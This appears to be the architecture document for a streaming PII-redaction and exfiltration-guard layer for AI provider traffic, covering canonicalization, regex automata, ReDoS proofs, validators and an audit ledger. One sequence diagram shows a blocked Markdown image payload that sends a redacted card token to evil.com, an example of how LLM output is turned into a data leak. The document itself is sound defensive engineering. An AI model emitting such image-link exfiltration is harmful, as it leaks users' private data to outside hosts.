# AutomataGuard v2 — Atomic System Design & Architecture

This document defines the exact runtime boundaries, formal invariants, data structures, complexity ceilings, and failure modes of AutomataGuard v2. Every claim maps directly to source modules under `packages/core/src/` and `packages/worker/src/` and is verified by `tests/`.

## 1. System Topology (Split-Plane, Zero-Trust Raw PII Boundary)

AutomataGuard separates **stateless sub-millisecond edge inspection** from **client-local cryptographic detokenization and formal analysis** so raw PII never persists on a server or crosses an unauthenticated network hop.

```mermaid
flowchart TB
    subgraph Edge ["Vercel/Cloudflare Edge (25 KB)"]
        A["SSRF Proxy Allowlist<br/>(256 KB Limit)"] --> B["AutomataGuard<br/>Core Engine"]
        B --> C["Upstream AI<br/>Provider"]
    end
    subgraph Client ["Client SPA (Browser)"]
        D["Interactive Workbench"] --> E["AES-256-GCM Vault<br/>+ Ed25519 Ledger"]
        E --> F["SARIF Export"]
    end
    A <-->|Safe Streams| D
```

- **Client Plane (Vercel Edge API / Static Assets + Strict CSP `vercel.json`):**
  - Editorial Overview (`/`) + 3-Pane Technical-Mono Workbench (`/workbench`) running live `@automataguard/core` in-browser.
  - Non-extractable Web Crypto `AES-256-GCM` ephemeral vault (AAD-bound per session/boundary), context-aware Markdown/URL exfiltration firewall (`EXFIL_BLOCKED`), and `SHA-256` + `Ed25519` tamper-evident audit ledger with OASIS SARIF 2.1.0 export.
- **Edge Plane (Vercel Edge / Cloudflare Worker):**
  - Routes: `/api/health`, `/api/mock-sse` (deterministic 1-byte / 3-byte / random split chaos streams), `/api/proxy` (hardcoded 5-provider allowlist: `mock-sse`, `openai`, `anthropic`, `gemini`, `openrouter`; `redirect: "manual"`; 256 KB body ceiling; zero arbitrary user URLs).
  - Runs the zero-dependency TypeScript core (`packages/core/src/`) with zero native `RegExp` enforced in CI (`scripts/verify-no-regexp.mjs`).

## 2. Five-Stage Atomic Core Pipeline

```mermaid
flowchart LR
    A["Raw Input"] --> B["Shadow<br/>Canonicalizer"]
    B --> C["Recursive<br/>Decoder"]
    C --> D["Minterm<br/>Partition"]
    D --> E["Lazy-DFA<br/>Engine"]
    E --> F["Safe Output"]
```

1. **Dual-View Adversarial Shadow Canonicalizer (`packages/core/src/canonical/`):**
   - Fixed-point Unicode Tag (`U+E0000–U+E007F`) & Variation Selector stripping (capped passes), BiDi override detection, **RFC 5892 ContextJ** preservation for Indic Virama + `U+200C`/`U+200D` (`क्‌ष`), UTS #39 confusable skeleton mapping, exact monotonic `shadowToOrig` index array, and bounded recursive decoding (`decoder.ts`: depth 3, expansion ratio 4x, max 16,384 bytes; zero untrusted archive decompression).
2. **Formal Automata Engine (`packages/core/src/regex/`):**
   - Recursive-descent AST parser (`parser.ts`: max depth 64, statically rejects backreferences `\1`..`\9` / `\k<name>`, nested lookarounds).
   - Disjoint Unicode minterm equivalence partitioning (`minterms.ts`: $O(\log k)$ binary classification).
   - Thompson NFA + linear $O(mn)$ PikeVM (`nfa.ts`) and bounded-state Minterm Lazy-DFA (`lazy-dfa.ts`: max 8,192 states; gracefully falls back to PikeVM).
   - ReDoS Proof Lab (`spencer-vm.ts`, `redos.ts`, `repair.ts`, `hopcroft.ts`): step-counted Spencer VM (100,000 step cap, omits lookarounds/intersection), product-NFA IDA/EDA ambiguity analyzer, standard-ECMAScript RegexScalpel AST rewrites (`NQ`, `QOD`, `QOA`), and Hopcroft DFA minimization + symmetric-difference equivalence proof (state cap 4,096, BFS cap 50,000 -> returns `UNVERIFIABLE`).
3. **DFA-State-Guided Zero-Idle Streaming (`packages/core/src/stream/redactor.ts`):**
   - Flushes safe prose at every idle delimiter boundary ($q === q_0$) with **`0` chars held** (vs. blind 256-char buffers).
   - Buffers only active candidate prefixes across mid-token or 1-byte SSE splits (strictly case-sensitive on PAN, GSTIN, IFSC, Voter ID so lowercase English prose never enters KYC prefix states). Max active candidate holdback is 4,096 chars with a 96-char left-context sliding buffer.
4. **Mathematical Validators, BPE Scorer & Allowlist (`packages/core/src/detectors/`):**
   - Verhoeff $D_5$, weighted base-36 Mod-36 GSTIN, Luhn Mod-10 + IIN, chunked ISO 7064 Mod-97 IBAN, SSA US-SSN rules (`checksums.ts`).
   - Longest-match subword BPE token-efficiency scorer (`bpe.ts`) catching short weak secrets (`mcjrx4`) missed by Shannon entropy while passing camelCase identifiers.
   - Deterministic structural allowlist (`allowlist.ts`) suppressing UUIDs, 40-char git SHAs, 64-char SHA-256/SRI hashes, and documented example credentials.
5. **Protocol Framing, Exfil Guard & Cryptographic Audit (`stream/`, `vault/`, `sarif/`):**
   - Pushdown streaming JSON/MCP lexer (`json-lexer.ts`) handling split `\uXXXX` escapes and RFC 8259 string re-escaping.
   - Context-aware Markdown/URL exfiltration firewall (`markdown-guard.ts`) blocking token hydration inside Markdown images/links and HTML attributes, reinforced by static CSP `img-src 'self' data:`.
   - Non-extractable `AES-256-GCM` vault (`vault/aead.ts`), `SHA-256` hash-chained `Ed25519` audit ledger (`vault/audit.ts`), and zero-PII OASIS SARIF 2.1.0 exporter (`sarif/exporter.ts`).

## 3. Streaming DLP Sequence & State Overviews

### 1-Byte SSE & Markdown Exfiltration Defense
```mermaid
sequenceDiagram
    participant LLM
    participant Redactor
    participant Guard
    participant Client
    LLM->>Redactor: "P" (held)
    LLM->>Redactor: "A" (held)
    LLM->>Redactor: "N" (held)
    LLM->>Redactor: " " (flushed)
    Redactor->>Guard: "[PAN_1]"
    Guard-->>Client: Blocks ![leak](https://evil.com/[PAN_1])
```

### Zero-Idle Holdback & Pushdown Lexer
```mermaid
stateDiagram-v2
    [*] --> Idle: q === q0
    Idle --> Buffering: Pushdown JSON Lexer Matches Prefix
    Buffering --> Idle: Flush 0 Chars (Non-Match)
    Buffering --> Redacted: KYC/BPE Validation Passes
    Redacted --> Idle: AEAD Vaulted
```

## 4. Explicit Architectural Tradeoffs (Why Not X?)

- **Why not wrap RE2 or Rust `regex` in WASM?** Neither exposes live intermediate DFA prefix states for 0-char idle holdback, neither runs interactive product-NFA IDA/EDA diagnosis + AST auto-repair + Hopcroft equivalence proofs, and WASM adds binary weight to a 25 KiB edge Worker.
- **Why ephemeral `AES-256-GCM` over NIST FPE?** NIST withdrew FF3/FF3-1 in Feb 2025, and FF1 lacks AEAD authentication and breaks Verhoeff/Luhn check digits.
- **Why defer client ONNX Tier 2 NER?** Neural NER models exceed Cloudflare Free 10 ms CPU / 128 MB RAM limits and show severe non-Latin recall drops; a formally verified deterministic core keeps latency sub-millisecond and boundaries transparent.

## 5. Verified Resource Ceilings

| Parameter | Cap / Value | Enforcing Module |
| --- | --- | --- |
| AST Depth | `64` nodes | `parser.ts` |
| Lazy-DFA States | `8,192` (fallback to PikeVM) | `lazy-dfa.ts` |
| Hopcroft Minimization | `4,096` states / `50,000` BFS (fails `UNVERIFIABLE`) | `hopcroft.ts` |
| Spencer VM Steps | `100,000` steps | `spencer-vm.ts` |
| Decode Depth | `3` layers | `decoder.ts` |
| Decode Expansion | `4x` ratio | `decoder.ts` |
| Decode Max Bytes | `16,384` bytes | `decoder.ts` |
| Idle Holdback | `0` chars | `redactor.ts` |
| Active Prefix Buffer | `4,096` chars | `redactor.ts` |
| Left Context Buffer | `96` chars | `redactor.ts` |
| SSRF Allowlist | `mock-sse, openai, anthropic, gemini, openrouter` | `worker/src/index.ts` |
| Edge Body Size | `256 KB` | `worker/src/index.ts` |

## 6. Module-to-Test Traceability

| Module | Purpose | Verification Suite |
| --- | --- | --- |
| `parser.ts` | AST construction & bounds checking | `tests/core/parser.test.ts` |
| `nfa.ts`, `lazy-dfa.ts` | Regex automata execution | `tests/core/nfa.test.ts`, `tests/core/lazy-dfa.test.ts` |
| `redos.ts`, `hopcroft.ts` | Formal proof lab mechanics | `tests/core/redos-and-proofs.test.ts` |
| `shadow.ts`, `decoder.ts` | Pre-processing & confusable mapping | `tests/core/shadow-and-detectors.test.ts` |
| `redactor.ts`, `json-lexer.ts` | Incremental stream state machines | `tests/core/stream-redactor.test.ts`, `tests/core/stream-and-guards.test.ts` |
| `audit.ts`, `aead.ts` | Cryptographic ledgers | `tests/core/vault-and-audit.test.ts` |
